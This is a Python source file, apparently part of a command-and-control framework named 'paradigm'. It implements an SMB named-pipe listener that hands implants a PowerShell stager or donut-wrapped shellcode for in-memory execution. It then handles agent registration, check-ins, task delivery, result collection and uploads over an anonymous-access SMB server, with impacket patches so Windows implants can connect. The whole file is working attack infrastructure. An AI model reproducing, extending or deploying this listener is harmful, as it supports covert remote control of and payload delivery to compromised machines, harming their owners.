#!/usr/bin/env python3
"""SmbListener — SMB named pipe agent-facing server using impacket."""

import json
import logging
import os
import re
import socket
import struct
import threading

from termcolor import colored

from paradigm.server.listeners.base import BaseListener
from paradigm.server.stagers.smb_powershell import get_smb_ps_stager


# ---------------------------------------------------------------------------
# impacket SMB server fixups for native Windows NamedPipeClientStream clients.
#
# impacket's SimpleSMBServer doesn't handle several pipe-specific SMB2
# operations that Windows sends before it even reaches READ/WRITE:
#   1. FSCTL_PIPE_WAIT  (0x00110018) — commented out in impacket
#   2. smb2Flush         — calls os.fsync(-2) which crashes on pipes
#   3. smb2QueryInfo     — falls through to os.stat() for pipe file classes
#
# We fix these by injecting handlers after server creation using the public
# getIoctls() and hookSmb2Command() APIs — no monkey-patching, no modifying
# impacket source.
# ---------------------------------------------------------------------------

def _patch_smb_server(smb_server):
    """Inject pipe-compatible handlers into an impacket SMBSERVER instance."""
    from impacket import smb3structs as smb2
    from impacket.smbserver import PIPE_FILE_DESCRIPTOR
    from impacket.nt_errors import STATUS_SUCCESS, STATUS_INVALID_HANDLE, \
        STATUS_ACCESS_DENIED, STATUS_INVALID_DEVICE_REQUEST
    from impacket.smbserver import STATUS_SMB_BAD_TID

    inner = smb_server.getServer()

    # --- Fix 1: Add FSCTL_PIPE_WAIT handler ---
    @staticmethod
    def fsctl_pipe_wait(connId, smbServer, ioctlRequest):
        # Pipe is always available — return success with empty output.
        return b'', STATUS_SUCCESS

    ioctls = inner.getIoctls()
    ioctls[smb2.FSCTL_PIPE_WAIT] = fsctl_pipe_wait

    # --- Fix 2: Override smb2Flush to no-op on pipes ---
    orig_flush = inner.hookSmb2Command(smb2.SMB2_FLUSH, None)

    @staticmethod
    def smb2Flush_fixed(connId, smbServer, recvPacket):
        connData = smbServer.getConnectionData(connId)
        respSMBCommand = smb2.SMB2Flush_Response()
        flushRequest = smb2.SMB2Flush(recvPacket['Data'])

        if recvPacket['TreeID'] in connData['ConnectedShares']:
            fid = flushRequest['FileID'].getData()
            if fid in connData['OpenedFiles']:
                fileHandle = connData['OpenedFiles'][fid]['FileHandle']
                errorCode = STATUS_SUCCESS
                if fileHandle != PIPE_FILE_DESCRIPTOR:
                    try:
                        os.fsync(fileHandle)
                    except Exception:
                        errorCode = STATUS_ACCESS_DENIED
                # else: pipe — no-op flush
            else:
                errorCode = STATUS_INVALID_HANDLE
        else:
            errorCode = STATUS_SMB_BAD_TID

        smbServer.setConnectionData(connId, connData)
        return [respSMBCommand], None, errorCode

    inner.hookSmb2Command(smb2.SMB2_FLUSH, smb2Flush_fixed)

    # --- Fix 3: Override smb2QueryInfo to handle pipe file classes ---
    orig_query_info = inner.hookSmb2Command(smb2.SMB2_QUERY_INFO, None)

    @staticmethod
    def smb2QueryInfo_fixed(connId, smbServer, recvPacket):
        connData = smbServer.getConnectionData(connId)
        queryInfo = smb2.SMB2QueryInfo(recvPacket['Data'])

        # Only intercept pipe file info classes; delegate everything else
        if queryInfo['InfoType'] == smb2.SMB2_0_INFO_FILE:
            fic = queryInfo['FileInfoClass']
            if fic in (smb2.SMB2_FILE_PIPE_INFO,
                       smb2.SMB2_FILE_PIPE_LOCAL_INFO,
                       smb2.SMB2_FILE_PIPE_REMOTE_INFO):
                # Check it's actually a pipe
                if queryInfo['FileID'].getData() == b'\xff' * 16:
                    if 'SMB2_CREATE' in connData['LastRequest']:
                        fileID = connData['LastRequest']['SMB2_CREATE']['FileID']
                    else:
                        fileID = queryInfo['FileID'].getData()
                else:
                    fileID = queryInfo['FileID'].getData()

                is_pipe = False
                if recvPacket['TreeID'] in connData['ConnectedShares']:
                    if fileID in connData['OpenedFiles']:
                        fh = connData['OpenedFiles'][fileID]['FileHandle']
                        is_pipe = (fh == PIPE_FILE_DESCRIPTOR)

                if is_pipe:
                    # Return a minimal pipe info structure
                    if fic == smb2.SMB2_FILE_PIPE_INFO:
                        # FILE_PIPE_INFORMATION: ReadMode(4) + CompletionMode(4)
                        info = struct.pack('<II', 0, 1)  # byte mode, queue operation
                    elif fic == smb2.SMB2_FILE_PIPE_LOCAL_INFO:
                        # FILE_PIPE_LOCAL_INFORMATION:
                        # NamedPipeType(4), NamedPipeConfiguration(4),
                        # MaximumInstances(4), CurrentInstances(4),
                        # InboundQuota(4), ReadDataAvailable(4),
                        # OutboundQuota(4), WriteQuotaAvailable(4),
                        # NamedPipeState(4), NamedPipeEnd(4)
                        info = struct.pack('<IIIIIIIIII',
                                           0,       # byte type
                                           0,       # full duplex
                                           0xFF,    # max instances
                                           1,       # current instances
                                           65536,   # inbound quota
                                           0,       # read data available
                                           65536,   # outbound quota
                                           65536,   # write quota available
                                           3,       # connected state
                                           0)       # client end
                    else:  # SMB2_FILE_PIPE_REMOTE_INFO
                        # FILE_PIPE_REMOTE_INFORMATION:
                        # CollectDataTime(8) + MaximumCollectionCount(4)
                        info = struct.pack('<QI', 0, 0)

                    resp = smb2.SMB2QueryInfo_Response()
                    resp['OutputBufferOffset'] = 0x48
                    resp['OutputBufferLength'] = len(info)
                    resp['Buffer'] = info
                    smbServer.setConnectionData(connId, connData)
                    return [resp], None, STATUS_SUCCESS

        # Not a pipe query — delegate to original handler
        # Re-hook original temporarily, call it, re-hook ours
        smbServer.setConnectionData(connId, connData)
        return orig_query_info(connId, smbServer, recvPacket)

    inner.hookSmb2Command(smb2.SMB2_QUERY_INFO, smb2QueryInfo_fixed)


def _recv_exact(sock: socket.socket, n: int) -> bytes:
    """Read exactly *n* bytes from *sock*, or raise on short read / closed."""
    buf = b""
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            raise ConnectionError("pipe socket closed")
        buf += chunk
    return buf


class _PipeHandler(threading.Thread):
    """Handles a single pipe connection forwarded from the impacket SMB server.

    Each connection corresponds to one agent's pipe session.  Messages use
    a length-prefixed JSON protocol: ``[4-byte big-endian length][JSON]``.
    """

    def __init__(self, conn: socket.socket, addr, listener: "SmbListener"):
        super().__init__(daemon=True)
        self.conn = conn
        self.addr = addr
        self.listener = listener

    def _send_msg(self, data: bytes):
        """Send a length-prefixed message."""
        self.conn.sendall(struct.pack("!i", len(data)))
        self.conn.sendall(data)

    def _recv_msg(self) -> dict:
        """Read one length-prefixed JSON message."""
        len_bytes = _recv_exact(self.conn, 4)
        msg_len = struct.unpack("!i", len_bytes)[0]
        if msg_len <= 0 or msg_len > 16 * 1024 * 1024:
            raise ConnectionError("bad message length")
        payload = _recv_exact(self.conn, msg_len)
        return json.loads(payload.decode("utf-8"))

    def run(self):
        try:
            while True:
                data = self._recv_msg()
                action = data.get("action", "")

                # Stage request: send the full agent script, close connection.
                # The bootstrap reconnects with the real agent afterward.
                if action == "stage":
                    agent_script = get_smb_ps_stager(
                        self.listener.callback_host,
                        self.listener.pipe_name,
                    )
                    self._send_msg(agent_script.encode("utf-8"))
                    return

                # Binary stage: send donut-wrapped native agent shellcode.
                # Used by the ASM stager for in-memory execution.
                if action == "stage_bin":
                    from paradigm.server.stagers.shellcode import get_shellcode_smb
                    raw = get_shellcode_smb(
                        callback_host=self.listener.callback_host,
                        pipe_name=self.listener.pipe_name,
                    )
                    self._send_msg(raw)
                    return

                # Normal agent protocol
                response = self._dispatch(data)
                resp_bytes = json.dumps(response).encode("utf-8")
                self._send_msg(resp_bytes)

        except (ConnectionError, OSError, struct.error):
            pass
        except Exception as e:
            print(colored("[WARN]", "yellow"),
                  f"Pipe handler error: {e}", flush=True)
        finally:
            try:
                self.conn.close()
            except OSError:
                pass

    def _dispatch(self, data: dict) -> dict:
        action = data.get("action", "")
        remote_addr = f"{self.addr[0]}:{self.addr[1]}" if self.addr else "pipe"

        if action == "register":
            return self.listener.handle_register(data, remote_addr)

        elif action == "checkin":
            return self.listener.handle_checkin(data)

        elif action == "inwards":
            agent_id = data.get("id", "")
            result = self.listener.handle_inwards(agent_id)
            if result is None:
                return {"status": "no_work"}
            return result

        elif action == "outwards":
            result = self.listener.handle_outwards(data)
            if isinstance(result, dict) and "error" in result:
                return result
            return {"status": "ok"}

        elif action == "upload":
            result = self.listener.handle_upload(data)
            return result

        else:
            return {"error": f"unknown action: {action}"}


class _PipeTcpServer(threading.Thread):
    """Local TCP server that accepts connections forwarded by impacket's SMB
    server for our named pipe.  Each accepted connection is handled in a
    dedicated ``_PipeHandler`` thread.
    """

    def __init__(self, listener: "SmbListener"):
        super().__init__(daemon=True)
        self.listener = listener
        self._sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self._sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self._sock.bind(("127.0.0.1", 0))
        self._sock.listen(16)
        self._sock.settimeout(1.0)
        self._stop_event = threading.Event()
        self.port = self._sock.getsockname()[1]

    def run(self):
        while not self._stop_event.is_set():
            try:
                conn, addr = self._sock.accept()
                handler = _PipeHandler(conn, addr, self.listener)
                handler.start()
            except socket.timeout:
                continue
            except OSError:
                if self._stop_event.is_set():
                    break
                raise

    def stop(self):
        self._stop_event.set()
        try:
            self._sock.close()
        except OSError:
            pass


class SmbListener(BaseListener):
    """Agent-facing SMB named pipe server using impacket."""

    def __init__(self,
                 listener_id: str,
                 name: str,
                 bind_host: str,
                 bind_port: int,
                 callback_host: str,
                 pipe_name: str,
                 storage_dir: str,
                 agents: dict,
                 jobs: dict,
                 queue,
                 results: dict,
                 socketio=None,
                 db=None,
                 job_lock=None):
        super().__init__(
            listener_id=listener_id,
            name=name,
            listener_type="smb",
            storage_dir=storage_dir,
            agents=agents,
            jobs=jobs,
            queue=queue,
            results=results,
            socketio=socketio,
            db=db,
            job_lock=job_lock,
        )
        self.bind_host = bind_host
        self.bind_port = bind_port
        self.callback_host = callback_host
        self.pipe_name = pipe_name

        self._smb_server = None
        self._smb_thread = None
        self._pipe_server = None

    def start(self):
        from impacket.smbserver import SimpleSMBServer

        # Start the local TCP pipe handler first
        self._pipe_server = _PipeTcpServer(self)
        self._pipe_server.start()

        # Create and configure the impacket SMB server
        self._smb_server = SimpleSMBServer(
            listenAddress=self.bind_host,
            listenPort=self.bind_port,
        )
        self._smb_server.setSMB2Support(True)

        # Inject pipe-compatible handlers for native Windows clients
        _patch_smb_server(self._smb_server)

        # No credentials are added — impacket grants access to all clients
        # when the credentials list is empty (anonymous/guest access).

        # Register our named pipe — impacket forwards pipe I/O to the local
        # TCP server where _PipeHandler speaks our length-prefixed protocol.
        self._smb_server.registerNamedPipe(
            self.pipe_name,
            ("127.0.0.1", self._pipe_server.port),
        )

        # Resolve port 0 to actual OS-assigned port
        actual_port = self._smb_server.getServer().socket.getsockname()[1]
        if self.bind_port == 0:
            self.bind_port = actual_port

        # Start the SMB server in a daemon thread (serve_forever blocks)
        self._startup_error = None
        self._smb_thread = threading.Thread(target=self._serve, daemon=True)
        self._smb_thread.start()

        # Give the thread a moment to crash or bind
        self._smb_thread.join(timeout=1.0)
        if self._startup_error:
            self._pipe_server.stop()
            raise self._startup_error
        if not self._smb_thread.is_alive():
            self._pipe_server.stop()
            raise RuntimeError(
                f"SMB listener thread died immediately on {self.bind_host}:{self.bind_port}"
            )

        print(colored("[LISTENER]", "cyan"),
              f"{self.name} started on smb://{self.bind_host}:{self.bind_port}"
              f" pipe={self.pipe_name}"
              f" (callback \\\\{self.callback_host}\\pipe\\{self.pipe_name})")

    def _serve(self):
        try:
            self._smb_server.start()
        except Exception as e:
            self._startup_error = e

    def stop(self):
        if self._smb_server:
            try:
                self._smb_server.stop()
            except Exception:
                pass
        if self._pipe_server:
            self._pipe_server.stop()
        if self._smb_thread:
            self._smb_thread.join(timeout=5)
        print(colored("[LISTENER]", "yellow"), f"{self.name} stopped")

    def is_alive(self):
        return self._smb_thread is not None and self._smb_thread.is_alive()

    def to_dict(self):
        return {
            "id": self.id,
            "name": self.name,
            "type": self.listener_type,
            "bind_host": self.bind_host,
            "bind_port": self.bind_port,
            "callback_host": self.callback_host,
            "callback_port": self.bind_port,
            "pipe_name": self.pipe_name,
            "tls": False,
            "tls_thumbprint": None,
            "alive": self.is_alive(),
            "url": f"\\\\{self.callback_host}\\pipe\\{self.pipe_name}",
        }

    def to_persist_dict(self) -> dict:
        return {
            **super().to_persist_dict(),
            "bind_host": self.bind_host,
            "bind_port": self.bind_port,
            "callback_host": self.callback_host,
            "pipe_name": self.pipe_name,
        }

    @classmethod
    def from_persist_dict(cls, cfg, *, storage_dir, agents, jobs, queue,
                          results, socketio=None, db=None, job_lock=None):
        return cls(
            listener_id=cfg["id"],
            name=cfg["name"],
            bind_host=cfg["bind_host"],
            bind_port=cfg["bind_port"],
            callback_host=cfg["callback_host"],
            pipe_name=cfg.get("pipe_name", "paradigm"),
            storage_dir=storage_dir,
            agents=agents,
            jobs=jobs,
            queue=queue,
            results=results,
            socketio=socketio,
            db=db,
            job_lock=job_lock,
        )

    @classmethod
    def from_request(cls, data, listener_id, *, storage_dir, agents, jobs,
                     queue, results, socketio=None, db=None, job_lock=None):
        callback_host = data.get("callback_host")
        if not callback_host:
            raise ValueError("missing callback_host")

        bind_port = data.get("bind_port", 445)
        try:
            bind_port = int(bind_port)
        except (ValueError, TypeError):
            raise ValueError("bind_port must be an integer")
        if not (0 <= bind_port <= 65535):
            raise ValueError("port must be between 0 and 65535")

        pipe_name = data.get("pipe_name", "paradigm")
        if not re.match(r'^[a-zA-Z0-9_-]+$', pipe_name):
            raise ValueError("pipe_name must be alphanumeric, hyphens, or underscores")

        return cls(
            listener_id=listener_id,
            name=data.get("name", f"smb-{pipe_name}"),
            bind_host=data.get("bind_host", "0.0.0.0"),
            bind_port=bind_port,
            callback_host=callback_host,
            pipe_name=pipe_name,
            storage_dir=storage_dir,
            agents=agents,
            jobs=jobs,
            queue=queue,
            results=results,
            socketio=socketio,
            db=db,
            job_lock=job_lock,
        )
